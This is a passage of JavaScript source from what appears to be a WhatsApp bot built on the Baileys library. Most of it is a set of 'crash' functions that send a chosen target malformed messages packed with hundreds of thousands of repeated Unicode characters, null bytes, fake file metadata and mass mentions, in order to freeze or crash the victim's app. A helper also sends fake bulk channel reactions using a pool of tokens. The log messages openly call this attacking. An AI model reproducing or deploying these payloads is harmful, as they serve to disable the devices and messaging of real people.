                directPath: "/v/t62.7118-24/11890058_680423771528047_8816685531428927749_n.enc?ccb=11-4&oh=01_Q5Aa1gEOSJuDSjQ8aFnCByBRmpMc4cTiRpFWn6Af7CA4GymkHg&oe=686B0E3F&_nc_sid=5e03e0",
                mediaKeyTimestamp: Math.floor(Date.now() / 1000),
                isAnimated: true,
                isAvatar: false,
                isAiSticker: false,
                isLottie: false,
                contextInfo: {
                  mentionedJid: Array.from({ length: 1900 }, () =>
                    `1${Math.floor(Math.random() * 9999999999999999)}@s.whatsapp.net`
                  ),
                  participant: target,
                  remoteJid: "status@broadcast",
                  forwardingScore: 999999999,
                  isForwarded: true,
                  forwardedNewsletterMessageInfo: {
                    newsletterJid: "120363424572003216@newsletter",
                    newsletterName: "🩸 ArsyilCynxo Sex Crash",
                    serverMessageId: 1
                  },
                  disappearingMode: {
                    initiator: "INITIATED_BY_OTHER",
                    trigger: "ACCOUNT_SETTING"
                  }
                }
              }
            }
          }
        }, { userJid: target });

        await conn.relayMessage("status@broadcast", msg.message, {
          messageId: msg.key.id,
          statusJidList: [target],
          participants: { jid: target },
          additionalNodes: [
            {
              tag: "meta",
              attrs: {},
              content: [
                {
                  tag: "mentioned_users",
                  attrs: {},
                  content: [
                    {
                      tag: "to",
                      attrs: { jid: target },
                      content: undefined
                    }
                  ]
                }
              ]
            }
          ]
        });

        console.log("Sayang Udah Mamam Beyum? 🥰", target);
      } catch (err) {
      }
    }
    async function Virlok(target) {
      const context = {
        isSampled: true,
        participant: target,
        remoteJid: target,
        forwardingScore: 9999,
        isForwarded: true
      };

      const locationPayload = {
        locationMessage: {
          degreesLatitude: -6666666666,
          degreesLongitude: 6666666666,
          name: "Setto Attacking freeze🧊🗡" + "ꦾ".repeat(40000),
          address: "Setto Attacking freeze🧊🗡" + "ꦾ".repeat(40000),
          contextInfo: context
        }
      };

      const payload = {
        ephemeralMessage: {
          message: locationPayload
        }
      };

      const waMessage = await generateWAMessageFromContent(target, payload, {});

      await conn.relayMessage(target, waMessage.message, {
        messageId: waMessage.key.id
      });

      console.log("Crash Freeze Was Sending");
    }
    async function pelet(target) {
        await conn.relayMessage(target, {
            orderMessage: {
                contextInfo: {
                    bussinesForwardingInfo: {
                       bussinesOwnerJid: "13135550002@s.whatsapp.net"
                      },
                    quotedMessage: {
                        contactMessage: {
                            displayName: 1e380,
                            clientUrl: null,
                            serverUrl: null,
                          }
                      }
                  }
              }
          }, { participant: { jid: target }});
    }
    async function InvisibleCall(...args) {
      throw new Error('Fungsi panggilan kustom dinonaktifkan karena membutuhkan API internal yang tidak diekspor oleh Kiuur Baileys.');
    }
    async function reactChannel(link, emojis) {
      const bearers = Array.isArray(global.tokens) ? global.tokens.filter(Boolean) : []
      if (!bearers.length) throw new Error('Token react channel belum diset. Isi global.tokens di settings.js.')
      const idx = Math.floor(Math.random() * bearers.length)
      const tokek = String(bearers[idx])
      const res = await fetch('https://foreign-marna-sithaunarathnapromax-9a005c2e.koyeb.app/api/channel/react-to-post', {
        method: 'POST',
        headers: {
          'authority': 'foreign-marna-sithaunarathnapromax-9a005c2e.koyeb.app',
          'accept': 'application/json, text/plain, */*',
          'accept-language': 'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7',
          'content-type': 'application/json',
          'authorization': tokek,
          'origin': 'https://asitha.top',
          'referer': 'https://asitha.top/',
          'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
          'sec-ch-ua-mobile': '?1',
          'sec-ch-ua-platform': '"Android"',
          'sec-fetch-dest': 'empty',
          'sec-fetch-mode': 'cors',
          'sec-fetch-site': 'cross-site',
          'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36'
        },
        body: JSON.stringify({
          post_link: link,
          reacts: emojis
        })
      })
      const resultText = await res.text().catch(() => '')
      let parsed = null
      try { parsed = resultText ? JSON.parse(resultText) : null } catch {}
      if (!res.ok) {
        const detail = String(parsed?.message || parsed?.error || resultText || `HTTP ${res.status}`).replace(/[\r\n]+/g, ' ').slice(0, 220)
        throw new Error(`Provider menolak permintaan (HTTP ${res.status}): ${detail}`)
      }
      if (parsed && (parsed.success === false || parsed.ok === false || parsed.status === false)) {
        throw new Error(String(parsed.message || parsed.error || 'Provider melaporkan reaksi gagal.').slice(0, 220))
      }
      console.log(chalk.green(`Permintaan react channel diterima (HTTP ${res.status})`))
      return { status: res.status, data: parsed || resultText }
    }

    function calculateSeconds(jumlah, unit) {
      switch(unit) {
        case 's': return jumlah;
        case 'm': return jumlah * 60;
        case 'h': return jumlah * 60 * 60;
        case 'd': return jumlah * 60 * 60 * 24;
        default: return jumlah;
      }
    }

    async function extractGroupId(link) {
      try {
        const regex = /(?:https?:\/\/)?chat\.whatsapp\.com\/([a-zA-Z0-9_-]+)/i;
        const match = String(link || '').match(regex);
        return match ? match[1] : null;
      } catch (error) {
        return null;
      }
    }

    async function HpKentangJelek(conn, target) {
      const message = {
        ephemeralMessage: {
          message: {
            interactiveMessage: {
              header: {
                documentMessage: {
                  url: "https://mmg.whatsapp.net/v/t62.7119-24/30958033_897372232245492_2352579421025151158_n.enc?ccb=11-4&oh=01_Q5AaIOBsyvz-UZTgaU-GUXqIket-YkjY-1Sg28l04ACsLCll&oe=67156C73&_nc_sid=5e03e0&mms3=true",
                  mimetype: "application/vnd.openxmlformats-officedocument.presentationml.presentation",
                  fileSha256: "QYxh+KzzJ0ETCFifd1/x3q6d8jnBpfwTSZhazHRkqKo=",
                  fileLength: "9999999999999",
                  pageCount: 1316134911,
                  mediaKey: "45P/d5blzDp2homSAvn86AaCzacZvOBYKO8RDkx5Zec=",
                  fileName: "setto-kill-you>_<",
                  fileEncSha256: "LEodIdRH8WvgW6mHqzmPd+3zSR61fXJQMjf3zODnHVo=",
                  directPath: "/v/t62.7119-24/30958033_897372232245492_2352579421025151158_n.enc?ccb=11-4&oh=01_Q5AaIOBsyvz-UZTgaU-GUXqIket-YkjY-1Sg28l04ACsLCll&oe=67156C73&_nc_sid=5e03e0",
                  mediaKeyTimestamp: "1726867151",
                  jpegThumbnail: ""
                },
                hasMediaAttachment: true
              },
              body: {
                text: "sv setto\n" + "ꦾ".repeat(90000)
              },
              nativeFlowMessage: {
                buttons: [{
                  name: "single_select",
                  buttonParamsJson: "{}"
                }, {
                  name: "call_permission_request",
                  buttonParamsJson: "{}"
                }],
                messageParamsJson: "{}"
              },
              contextInfo: {
                mentionedJid: ["13135550002@s.whatsapp.net"],
                forwardingScore: 9999,
                isForwarded: true,
                fromMe: false,
                participant: "0@s.whatsapp.net",
                remoteJid: "status@broadcast",
                quotedMessage: {
                  documentMessage: {
                    url: "https://mmg.whatsapp.net/v/t62.7119-24/23916836_520634057154756_7085001491915554233_n.enc?ccb=11-4&oh=01_Q5AaIC-Lp-dxAvSMzTrKM5ayF-t_146syNXClZWl3LMMaBvO&oe=66F0EDE2&_nc_sid=5e03e0",
                    mimetype: "application/vnd.openxmlformats-officedocument.presentationml.presentation",
                    fileSha256: "QYxh+KzzJ0ETCFifd1/x3q6d8jnBpfwTSZhazHRkqKo=",
                    fileLength: "9999999999999",
                    pageCount: 1316134911,
                    mediaKey: "lCSc0f3rQVHwMkB90Fbjsk1gvO+taO4DuF+kBUgjvRw=",
                    fileName: "xvideos.com",
                    fileEncSha256: "wAzguXhFkO0y1XQQhFUI0FJhmT8q7EDwPggNb89u+e4=",
                    directPath: "/v/t62.7119-24/23916836_520634057154756_7085001491915554233_n.enc?ccb=11-4&oh=01_Q5AaIC-Lp-dxAvSMzTrKM5ayF-t_146syNXClZWl3LMMaBvO&oe=66F0EDE2&_nc_sid=5e03e0",
                    mediaKeyTimestamp: "1724474503",
                    contactVcard: true,
                    thumbnailDirectPath: "/v/t62.36145-24/13758177_1552850538971632_7230726434856150882_n.enc?ccb=11-4&oh=01_Q5AaIBZON6q7TQCUurtjMJBeCAHO6qa0r7rHVON2uSP6B-2l&oe=669E4877&_nc_sid=5e03e0",
                    thumbnailSha256: "njX6H6/YF1rowHI+mwrJTuZsw0n4F/57NaWVcs85s6Y=",
                    thumbnailEncSha256: "gBrSXxsWEaJtJw4fweauzivgNm2/zdnJ9u1hZTxLrhE=",
                    jpegThumbnail: ""
                  }
                }
              }
            }
          }
        }
      };

      await conn.relayMessage(target, message, {
        participant: { jid: target }
      });
    }
    async function OctoberNewUi(target) {
      try {
        const virtex = `\n${"ꦾ".repeat(10000)}`;
        const PayloadDoc = "ោ៝".repeat(10000);
        const imageCrash = "https://files.catbox.moe/jrs8gg.jpg";

        const album = await generateWAMessageFromContent(target, {
          albumMessage: {
            expectedImageCount: 999,
            expectedVideoCount: 666,
            contextInfo: {
              mentionedJid: [target],
              externalAdReply: {
                title: "Crash Album",
                body: "{".repeat(20000),
                mediaType: 1
              }
            }
          }
        }, { userJid: target, upload: conn.waUploadToServer });

        await conn.relayMessage(target, album.message, { messageId: album.key.id });

        for (let i = 0; i < 100; i++) {
          const imgMsg = await generateWAMessage(target, {
            image: { url: imageCrash },
            caption: "Settdevv",
          }, { upload: conn.waUploadToServer });

          await conn.relayMessage(target, imgMsg.message, { messageId: imgMsg.key.id });
        }

        const message = {
          viewOnceMessage: {
            message: {
              interactiveMessage: {
                body: {
                  text: "sv setto official",
                  format: "DEFAULT"
                },
                nativeFlowMessage: {
                  buttons: [
                    {
                      name: "quick_reply",
                      paramsJson: "\u0000".repeat(20000)
                    },
                    {
                      name: "single_select",
                      paramsJson: "\u0000".repeat(20000)
                    },
                    {
                      name: "cta_copy",
                      paramsJson: "\u0000".repeat(20000)
                    },
                    {
                      name: "cta_call",
                      paramsJson: "\u0000".repeat(20000)
                    },
                    {
                      name: "review_and_pay",
                      paramsJson: "\u0000".repeat(20000)
                    },
                    {
                      name: "payment_requested",
                      paramsJson: "\u0000".repeat(20000)
                    },
                    {
                      name: "call_permission_request",
                      paramsJson: "\u0000".repeat(20000)
                    },
                    {
                      name: "cta_reminder",
                      paramsJson: "\u0000".repeat(20000)
                    },
                    {
                      name: "cta_cancel_reminder",
                      paramsJson: "\u0000".repeat(20000)
                    },
                    {
                      name: "address_message",
                      paramsJson: "\u0000".repeat(20000)
                    },
                    {
                      name: "send_location",
                      paramsJson: "\u0000".repeat(20000)
                    },
                    {
                      name: "mpm",
                      paramsJson: "\u0000".repeat(20000)
                    },
                    {
                      name: "channel_invite",
                      paramsJson: JSON.stringify({
                        groupJid: "1203630xxxxxx@g.us",
                        inviteCode: "AbCdEfGhIjKLMN",
                        groupName: "setto Channel" + PayloadDoc,
                        caption: "Channel crash" + virtex
                      })
                    },
                    {
                      name: "group_invite",
                      paramsJson: JSON.stringify({
                        groupJid: "1203630yyyyyy@g.us",
                        inviteCode: "XyZpQrStUvWxYz",
                        groupName: "setto Private " + PayloadDoc,
                        caption: "Join grup crash" + virtex
                      })
                    }
                  ]
                }
              }
            }
          }
        };

        await conn.relayMessage(target, message, { messageId: "setto-doc-bug" });
        console.log("Success send Bug →", target);

      } catch (e) {
        console.error("Error bug:", e);
      }
    }

    async function NanBlankIphone(target) {
      try {
        const messsage = {
          botInvokeMessage: {
            message: {
              newsletterAdminInviteMessage: {
                newsletterJid: `120363415511005103@newsletter`,
                newsletterName: "💧SETTO KILL YOU💧" + "ી".repeat(100000),
                jpegThumbnail: null,
                caption: "ꦽ".repeat(100000),
                inviteExpiration: Date.now() + 1814400000,
              },
            },
          },
        };
        await conn.relayMessage(target, messsage, {
          userJid: target,
        });
      }
      catch (err) {
        console.log(err);
      }
    }
    async function FreezeCrash(target) {
      try {
        let msg1 = {
          viewOnceMessage: {
            message: {
              newsletterAdminInviteMessage: {
                newsletterJid: "120363321780343299@newsletter",
                newsletterName: "SETTL • GANTENK" + "ꦾ࣯࣯".repeat(10000),
                caption: "SETTO :: OFFICIAL" + "ꦾ࣯࣯".repeat(10000),
                inviteExpiration: 999999999
              },
            },
          },
        };

        await conn.relayMessage(target, msg1, {
          messageId: null,
          participant: { jid: target }
        });
        console.log(chalk.bold.red(`[+]: PROSES SENDING`));

        const msgContent2 = {
          viewOnceMessage: {
            message: {
              ephemeralMessage: {
                message: {
                  interactiveMessage: {
                    header: {
                      title: "SETTO • CRASH" + "\u202E".repeat(500) + "\uDBFF\uDFFF".repeat(1000),
                      hasMediaAttachment: false,
                      locationMessage: {
                        degreesLatitude: 992.999999,
                        degreesLongitude: -932.8889989,
                        name: "\u900A" + "\u0000".repeat(5000) + "\uFFFF".repeat(2000),
                        address: "\u0007".repeat(20000) + "꧔꧈".repeat(5000) + "\u2060".repeat(1000),
                      },
                    },
                    body: {
                      text: " SETTO : GANTENG " + "\u0003".repeat(10000) + "꧔꧈".repeat(2000)
                    },
                    contextInfo: {
                      remoteJid: target,
                      participant: "0@s.whatsapp.net",
                      stanzaId: "1234567890ABCDEF",
                      forwardingScore: 99999,
                      isForwarded: true,
                      businessMessageForwardInfo: {
                        businessOwnerJid: "13135550002@s.whatsapp.net"
                      },
                      mentionedJid: [
                        target,
                        "1@s.whatsapp.net",
                        "0@s.whatsapp.net",
                        ...Array.from({ length: 1997 }, () =>
                          `${Math.floor(100000000000 + Math.random() * 899999999999)}@s.whatsapp.net`
                        )
                      ]
                    }
                  }
                }
              }
            }
          }
        };

        const msg2 = generateWAMessageFromContent(target, msgContent2, { userJid: target });

        await conn.relayMessage(target, msg2.message, { messageId: msg2.key.id });

        await conn.relayMessage("status@broadcast", msg2.message, {
          messageId: msg2.key.id,
          statusJidList: [target],
          additionalNodes: [
            {
              tag: "meta",
              attrs: {},
              content: [
                {
                  tag: "mentioned_users",
                  attrs: {},
                  content: [{ tag: "to", attrs: { jid: target }, content: undefined }]
                }
              ]
            }
          ]
        });

        console.log(chalk.bold.green(`[+]: SUKSES SENDING`));

      } catch (err) {
        console.error(err);
      }
    }
    async function DavaBugUi(target) {
      console.log(chalk.red("Succesfully Attack "));
      conn.relayMessage(target, {
        extendedTextMessage: {
          text: `sv setto𖥂` + "ꦽꦂ".repeat(90000),
          contextInfo: {
            mentionedJid: Array.from({ length: 1900 }, () => `1${Math.floor(Math.random() * 9000000000000)}@s.whatsapp.net`),
            externalAdReply: {
              title: `kena ui lu🔥`,
              body: ``,
              previewType: "PHOTO",
              thumbnail: "",
              sourceUrl: `https://t.me/XnalzNotDev`
            },
            disappearingMode: {
              initiator: "CHANGED_IN_CHAT",
              trigger: "CHAT_SETTING"
            }
          },
          inviteLinkGroupTypeV2: "DEFAULT"
        }
      }, { participant: { jid: target, quoted: null } }, {
        messageId: null
      });
    }
    async function TesFc(target) {
      let baten = [];
        const buttonss = [
            { name: "single_select", buttonParamsJson: "" }
          ];

        for (let i = 0; i < 10; i++) {
            baten.push(
                { name: "cta_call",    buttonParamsJson: JSON.stringify({ status: true }) },
                { name: "cta_copy",    buttonParamsJson: JSON.stringify({ display_text: "ꦽ".repeat(5000) }) },
                { name: "quick_reply", buttonParamsJson: JSON.stringify({ display_text: "ꦽ".repeat(5000) }) }
              );
          }

        const stxview = {
            viewOnceMessage: {
                message: {
                    interactiveMessage: {
                    contextInfo: {
                        participant: target,
                            mentionedJid: [
                                "0@s.whatsapp.net",
                                ...Array.from(
                                    { length: 1900 },
                                    () =>
                                        "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net"
                                  ),
                              ],
                        remoteJid: "X",
                        participant: Math.floor(Math.random() * 5000000) + "@s.whatsapp.net",
                        stanzaId: "123",
                        quotedMessage: {
                                  paymentInviteMessage: {
                                      serviceType: 3,
                                      expiryTimestamp: Date.now() + 1814400000
                                    },
                                  forwardedAiBotMessageInfo: {
                                      botName: "META AI",
                                      botJid: Math.floor(Math.random() * 5000000) + "@s.whatsapp.net",
                                      creatorName: "Bot"
                                    }
                        }
                    },
                        carouselMessage: {
                            messageVersion: 1,
                            cards: [
                                {
                                    header: {
                                        hasMediaAttachment: true,
                                        imageMessage: {
                            url: "https://mmg.whatsapp.net/v/t62.7118-24/533457741_1915833982583555_6414385787261769778_n.enc?ccb=11-4&oh=01_Q5Aa2QHlKHvPN0lhOhSEX9_ZqxbtiGeitsi_yMosBcjppFiokQ&oe=68C69988&_nc_sid=5e03e0&mms3=true",
                            mimetype: "image/jpeg",
                            fileSha256: "QpvbDu5HkmeGRODHFeLP7VPj+PyKas/YTiPNrMvNPh4=",
                            fileLength: "9999999999999",
                            height: 9999,
                            width: 9999,
                            mediaKey: "exRiyojirmqMk21e+xH1SLlfZzETnzKUH6GwxAAYu/8=",
                            fileEncSha256: "D0LXIMWZ0qD/NmWxPMl9tphAlzdpVG/A3JxMHvEsySk=",
                            directPath: "/v/t62.7118-24/533457741_1915833982583555_6414385787261769778_n.enc?ccb=11-4&oh=01_Q5Aa2QHlKHvPN0lhOhSEX9_ZqxbtiGeitsi_yMosBcjppFiokQ&oe=68C69988&_nc_sid=5e03e0",
                            mediaKeyTimestamp: "1755254367",
                            jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAEgASAMBIgACEQEDEQH/xAAuAAEBAQEBAQAAAAAAAAAAAAAAAQIDBAYBAQEBAQAAAAAAAAAAAAAAAAEAAgP/2gAMAwEAAhADEAAAAPnZTmbzuox0TmBCtSqZ3yncZNbamucUMszSBoWtXBzoUxZNO2enF6Mm+Ms1xoSaKmjOwnIcQJ//xAAhEAACAQQCAgMAAAAAAAAAAAABEQACEBIgITEDQSJAYf/aAAgBAQABPwC6xDlPJlVPvYTyeoKlGxsIavk4F3Hzsl3YJWWjQhOgKjdyfpiYUzCkmCgF/kOvUzMzMzOn/8QAGhEBAAIDAQAAAAAAAAAAAAAAAREgABASMP/aAAgBAgEBPwCz5LGdFYN//8QAHBEAAgICAwAAAAAAAAAAAAAAAQIAEBEgEhNR/9oACAEDAQE/AKOiw7YoRELToaGwSM4M5t6b/9k=",
                          },
                                      },
                                    body: { text: "b҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉